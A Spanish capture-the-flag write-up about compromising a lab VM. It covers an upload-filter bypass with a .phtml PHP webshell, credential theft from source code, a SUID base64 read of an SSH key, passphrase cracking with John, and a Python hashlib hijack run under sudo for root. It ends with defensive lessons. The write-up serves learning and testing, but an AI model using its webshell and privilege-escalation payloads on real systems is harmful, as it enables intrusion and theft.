# CTF Writeup - Universidad Bridgenton (192.168.1.43)

**Fecha:** 2026-05-22
**Atacante:** Kali (192.168.1.140)
**Objetivo:** 192.168.1.43

## Resumen
| Item | Valor |
|---|---|
| Sistema | Debian 12 (Bookworm) - Bridgenton |
| Servicios | SSH (22), HTTP (80) |
| Vector inicial | Bypass de filtro de extensiones en upload (`.phtml`) |
| Pivot | Lectura de fuente PHP → credenciales hardcoded → SUID base64 → clave SSH cifrada |
| Escalada | Library hijacking de `hashlib` en script con sudo NOPASSWD |
| **Flag user** | `8e18fa38b2b24be6999bf8bf00a47cb5` |
| **Flag root** | `73f441f6bf5ed73b61dc53d317d51478` |

---

## Fase 1: Reconocimiento

### Ping
```
ping -c 2 192.168.1.43  → TTL=64 (Linux)
```

### Nmap full port scan
```bash
nmap -p- --min-rate=1000 -T4 192.168.1.43
```
```
22/tcp open  ssh     OpenSSH 9.2p1 Debian 2+deb12u2
80/tcp open  http    Apache httpd 2.4.57 (Debian)
```

Host: Debian 12. VirtualBox VM.

### Enumeración web
Página: "Universidad Bridgenton". Enlaces:
- `registro.php` — formulario con upload de imagen
- `login.php` — POST a `procesar_login.php`
- `profesorado.html` — 3 emails: juan.perez@thl.com, maria.gomez@thl.com, james@thl.com

### Gobuster
```
gobuster dir -u http://192.168.1.43/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x php
```
Resultados:
- `/uploads/` (301, listing abierto)
- `/javascript/`
- `registrar.php` (decoy)
- `bienvenida.php` (302 → login.php)

---

## Fase 2: Explotación web

### Intentos fallidos de upload
`procesar_registro.php` rechaza todo con error genérico de extensión, incluso `.jpg` válido. Tras probar muchos MIME types, manuales multipart, y endpoints, descubrí que el filtro acepta sólo extensiones del blacklist mal definido.

### Bypass: `.phtml`
Probando extensiones alternativas de PHP:
```bash
for ext in jpg jpeg png JPG php php3 phtml phar phps PNG.php; do
  curl -X POST .../procesar_registro.php -F "archivo=@/tmp/test.$ext;type=image/jpeg" ...
done
```
**Sólo `.phtml` fue aceptado** → Apache lo ejecuta como PHP por defecto.

### Webshell
```php
<?php if(isset($_GET['cmd'])){system($_GET['cmd']);} ?>
```
Subido como `shell.phtml` → accesible en `http://192.168.1.43/uploads/shell.phtml?cmd=id`
```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
hostname=Bridgenton
```

---

## Fase 3: Movimiento lateral (www-data → james)

### Lectura del código fuente
```bash
curl -G shell.phtml --data-urlencode "cmd=cat /var/www/html/procesar_login.php"
```
Credenciales hardcoded:
```php
if ($email === "james@thl.com" && $password === "bridgenton_200189")
```
Pero esta contraseña **no funciona en SSH**.

### Enumeración SUID
```bash
find / -perm -4000 -type f 2>/dev/null
```
Entre otros: `/usr/bin/base64` con permisos `-rwsr-xr-x james james`
→ SUID owned by **james** (no root): permite leer cualquier archivo legible por james como james.

### Extracción de la clave SSH de james
```bash
base64 /home/james/.ssh/id_rsa | base64 -d
```
Clave RSA OpenSSH cifrada (AES-256-CTR + bcrypt).

### Crack del passphrase con John
```bash
ssh2john james_id_rsa > james_hash
john --wordlist=/usr/share/wordlists/rockyou.txt james_hash
```
→ Passphrase: **`bowwow`**

### Login SSH como james
```bash
ssh -i james_id_rsa james@192.168.1.43
```
Grupos: `cdrom, floppy, sudo, audio, dip, video, plugdev, users, netdev` (en grupo `sudo`)

**Flag user:** `/home/james/user.txt` → `8e18fa38b2b24be6999bf8bf00a47cb5`

---

## Fase 4: Escalada de privilegios (james → root)

### sudo -l
```
(root) NOPASSWD: /usr/bin/python3 /opt/example.py
```

### Análisis del script
`/opt/example.py`:
```python
import hashlib
if __name__ == '__main__':
    cadena = "Hola esta es mi cadena"
    print(hashlib.md5(cadena.encode()).hexdigest())
```

### Vector: Python library hijacking
Cuando se ejecuta `python3 /opt/example.py`, Python prepende `/opt/` a `sys.path`. El directorio `/opt/` es **escribible por james** (`drwxr-xr-x james root`). Un archivo `/opt/hashlib.py` propio sobrescribe el `hashlib` estándar.

### Payload
```python
# /opt/hashlib.py
import os
os.system('cp /root/root.txt /tmp/root.txt; chmod 777 /tmp/root.txt; id > /tmp/whoami.txt')
class _M:
    def hexdigest(self): return 'pwned'
def md5(x): return _M()
```

### Ejecución
```bash
sudo /usr/bin/python3 /opt/example.py
# output: pwned
cat /tmp/root.txt
# → 73f441f6bf5ed73b61dc53d317d51478
cat /tmp/whoami.txt
# → uid=0(root) gid=0(root) grupos=0(root)
```

**Flag root:** `73f441f6bf5ed73b61dc53d317d51478`

---

## Conclusiones y lecciones

1. **Whitelist > Blacklist** para subida de archivos. La lista debe ser positiva (.jpg, .jpeg, .png), no negativa. Apache ejecuta `.phtml`, `.phar`, `.pht`, `.phps`, etc.
2. **Validar también el MIME real** con `finfo_file()` o `getimagesize()`.
3. **Nunca hardcodear credenciales** en código fuente accesible vía RCE.
4. **SUID en binarios estándar** (base64, find, vim…) es equivalente a privesc. Usar listas tipo GTFOBins para auditar.
5. **sudo NOPASSWD sobre intérpretes** (python, perl, etc.) o scripts en directorios escribibles = root inmediato.
6. **Proteger sys.path**: el directorio del script Python siempre va primero en sys.path; si no es root-only escribible, hay library hijacking.
